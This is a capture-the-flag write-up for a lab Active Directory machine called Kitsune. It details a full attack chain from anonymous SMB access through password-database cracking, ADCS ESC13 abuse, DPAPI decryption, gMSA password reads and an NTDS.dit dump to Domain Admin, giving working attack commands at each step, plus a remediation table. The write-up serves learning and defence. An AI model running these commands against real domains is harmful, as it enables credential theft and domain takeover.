---
title: Kitsune — CTF Writeup
aliases:
  - Kitsune
  - HackSmarter Kitsune
tags:
  - ctf
  - hacksmarter
  - activedirectory
  - adcs
  - gmsa
  - backup-operators
  - dpapi
status: solved
difficulty: Easy
date: 2026-12-01
target: 10.0.31.232
domain: kitsune.local
---

# Kitsune — CTF Writeup

> [!summary] TL;DR
> Anonymous SMB → cracked Password Safe DB → `ranch` → **ESC13** cert → `HelpDesk` → `GenericAll` on `schlop` → DPAPI cred decrypt → `pebble` → `ReadGMSAPassword` → `SVC_GMSA$` → **Backup Operators** → `NTDS.dit` → Domain Admin → `root.txt`.

## Attack Chain Overview

```mermaid
flowchart LR
    A[Anonymous SMB<br/>Files share] --> B[logins.psafe3<br/>pwsafe2john + john]
    B --> C[ranch creds]
    C --> D[ESC13<br/>kitsune-DC01-CA]
    D --> E[HelpDesk group]
    E --> F[GenericAll on schlop<br/>password reset]
    F --> G[schlop WinRM<br/>DPAPI decrypt]
    G --> H[pebble creds]
    H --> I[IT group<br/>ReadGMSAPassword]
    I --> J[SVC_GMSA$ hash]
    J --> K[Backup Operators<br/>SeBackupPrivilege]
    K --> L[NTDS.dit dump<br/>secretsdump]
    L --> M[Domain Admin<br/>root.txt]
```

## 1. Unauthenticated Enumeration

```bash
enum4linux-ng -A 10.0.31.232
```

- Anonymous bind as `anonymous` succeeded.
- Discovered SMB share **`Files`**.

```bash
smbclient //10.0.31.232/Files -N
```

Found `logins.psafe3` (Password Safe database).

> [!note]
> `-N` = null session. The share allowed anonymous read, which is the root cause of the initial exposure.

## 2. Cracking the Password Safe DB

```bash
pwsafe2john logins.psafe3 > psafe.hash
john --wordlist=/usr/share/wordlists/rockyou.txt psafe.hash
```

Recovered credentials for **`ranch`**.

> [!tip]
> Password Safe (`.psafe3`) master passwords are crackable offline with `rockyou.txt` if weak. Never store these on a world-readable share.

## 3. ADCS — ESC13

```bash
certipy-ad find -u 'ranch@kitsune.local' -p '<password>' -dc-ip 10.0.31.232 -vulnerable
```

- Vulnerable template/config: **ESC13** on CA **`kitsune-DC01-CA`**.
- Issuance policy linked to group **`CN=HelpDesk,CN=Users,DC=kitsune,DC=local`**.
- Requesting a cert from this template as `ranch` grants the **`HelpDesk`** group identity.

```bash
certipy-ad req -u 'ranch@kitsune.local' -p '<password>' -ca kitsune-DC01-CA -template <template> -dc-ip 10.0.31.232
```

> [!info] What is ESC13?
> A certificate template with an **issuance policy** OID linked to a group. A principal who can enroll gets a cert whose policy maps to that group's SID — effectively group membership via certificate.

## 4. HelpDesk → GenericAll on schlop

BloodHound:

```
(HelpDesk) --GenericAll--> (schlop@kitsune.local)
```

Password reset as `HelpDesk`:

```bash
net rpc password schlop '<NewPassword>' -U 'kitsune.local/HelpDesk%<password>' -S 10.0.31.232
# or via bloodyAD
bloodyAD --host 10.0.31.232 -d kitsune.local -u HelpDesk -p '<password>' set password schlop '<NewPassword>'
```

> [!warning]
> `GenericAll` on a user object = full control (reset password, set SPN, etc.). This is a Tier-0-adjacent ACE that should never be delegated to HelpDesk.

## 5. schlop Foothold → DPAPI Decrypt

```bash
evil-winrm -i 10.0.31.232 -u schlop -p '<NewPassword>'
```

Found `C:\Users\schlop\Documents\networkAuth.cred` (Export-Clixml PSCredential).

```powershell
$cred = Import-Clixml "C:\Users\schlop\Documents\networkAuth.cred"
$cred.GetNetworkCredential().Password
```

> [!important] Why this works
> DPAPI encryption is bound to **user + machine**. Since we're `schlop` on the same host, decryption succeeds in-session. No cracking needed.

Recovered: **`pebble`** credentials.

## 6. BloodHound → gMSA Read

```
(pebble) ∈ (IT@kitsune.local)
(IT@kitsune.local) --ReadGMSAPassword--> (SVC_GMSA$@kitsune.local)
```

## 7. gMSA Extraction (the friction)

### Failed attempts

```bash
# 1) NTLM bind
python3 gMSADumper.py -u pebble -p '<password>' -d kitsune.local
# → LDAPBindError: strongerAuthRequired

# 2) Kerberos path
python3 gMSADumper.py -k -d kitsune.local -l 10.0.31.232
# → GSSError: Cannot find KDC for realm "KITSUNE.LOCAL"
# (after fixing krb5.conf) → still strongerAuthRequired
```

> [!bug] Root cause
> `strongerAuthRequired` = DC enforces **LDAP signing / channel binding**. `gMSADumper` (ldap3) falls back to an unsigned bind, so the DC rejects it. Kerberos alone doesn't help if the tool doesn't do a properly signed SASL bind.

### Working methods

```bash
# Option A: bloodyAD (signed bind)
bloodyAD --host 10.0.31.232 -d kitsune.local -u pebble -p '<password>' \
  get object 'SVC_GMSA$' --attr msDS-ManagedPassword

# Option B: nxc (auto LDAPS)
nxc ldap 10.0.31.232 -u pebble -p '<password>' -d kitsune.local --gmsa
```

→ NT hash for **`SVC_GMSA$`**.

## 8. Backup Operators → Domain Admin

```bash
whoami /priv   # as SVC_GMSA$ → SeBackupPrivilege Enabled
```

`SVC_GMSA$` ∈ **`Backup Operators`**.

### Automated (nxc module)

```bash
nxc smb 10.0.31.232 -u 'SVC_GMSA$' -H <NTLM-Hash> -d kitsune.local -M backup_operator
```

> [!note]
> The `backup_operator` module handles the backup + exfil internally. **No `impacket-smbserver` required.**

### Manual (fallback)

```powershell
# diskshadow script
set context persistent nowriters
add volume c: alias mydrive
create
expose %mydrive% w:

diskshadow /s script.txt
robocopy /b W:\Windows\NTDS C:\Windows\Temp ntds.dit
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
```

```bash
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

→ Domain Admin NTLM hash → DA → **`root.txt`**.

## Key Takeaways

- **ESC13** was the pivot: issuance policy → group → targeted ACL abuse.
- Two distinct credential-recovery paths: **offline crack** (psafe3) vs **online DPAPI** (context-bound).
- `strongerAuthRequired` is the signature of LDAP signing enforcement — fix is **LDAPS / signed SASL** (bloodyAD/nxc), not plain ldap3 NTLM.
- **gMSA + Backup Operators** turned a service-account hash into full domain compromise.

## Remediation

| Finding | Fix |
|---|---|
| Anonymous SMB read on `Files` | Remove anonymous access; audit share ACLs |
| `logins.psafe3` on share | Never store password DBs on shares; rotate `ranch` |
| ESC13 template | Remove issuance policy/group link; audit templates |
| `HelpDesk` has `GenericAll` on `schlop` | Remove ACE; tier HelpDesk |
| `IT` group `ReadGMSAPassword` on `SVC_GMSA$` | Audit gMSA ACEs; least privilege |
| `SVC_GMSA$` in Backup Operators | Keep Backup Operators off service accounts / Tier-0 |
| LDAP signing not enforced everywhere | Enforce signing + channel binding domain-wide |

## References

- [ESC13 — Certipy](https://github.com/ly4k/Certipy)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [NetExec modules](https://www.netexec.wiki/)
- [gMSA abuse — msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/)